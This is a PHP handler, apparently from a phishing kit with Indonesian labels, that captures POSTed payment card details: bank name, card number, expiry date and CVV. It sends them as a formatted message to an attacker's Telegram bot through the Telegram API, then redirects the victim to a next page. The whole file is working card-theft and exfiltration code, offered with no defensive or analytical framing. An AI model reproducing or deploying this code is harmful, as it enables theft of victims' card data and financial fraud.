<?php
include "../telegram.php";
session_start();

$kelaslist = $_POST['kelaslist'];
$nik = $_POST['nik'];
$kode = $_POST['kode'];
$nomor = $_POST['nomor'];

$_SESSION['kelaslist'] = $kelaslist;
$_SESSION['nik'] = $nik;
$_SESSION['kode'] = $kode;
$_SESSION['nomor'] = $nomor;
$message = "
✧━━━━━ *BANK LAIN* ━━━━━✧
 *NAMABANK     :* ".$kelaslist."
 *NO KARTU     :* ".$nik."
️ *MASA BERLAKU :* ".$kode."
 *CVV          :* ".$nomor."
 ";
function sendMessage($id_telegram, $message, $id_botTele) {
    $url = "https://api.telegram.org/bot" . $id_botTele . "/sendMessage?parse_mode=markdown&chat_id=" . $id_telegram;
    $url = $url . "&text=" . urlencode($message);
    $ch = curl_init();
    $optArray = array(CURLOPT_URL => $url, CURLOPT_RETURNTRANSFER => true);
    curl_setopt_array($ch, $optArray);
    $result = curl_exec($ch);
    curl_close($ch);
}
sendMessage($id_telegram, $message, $id_botTele);
header('Location:../two.html');
?>
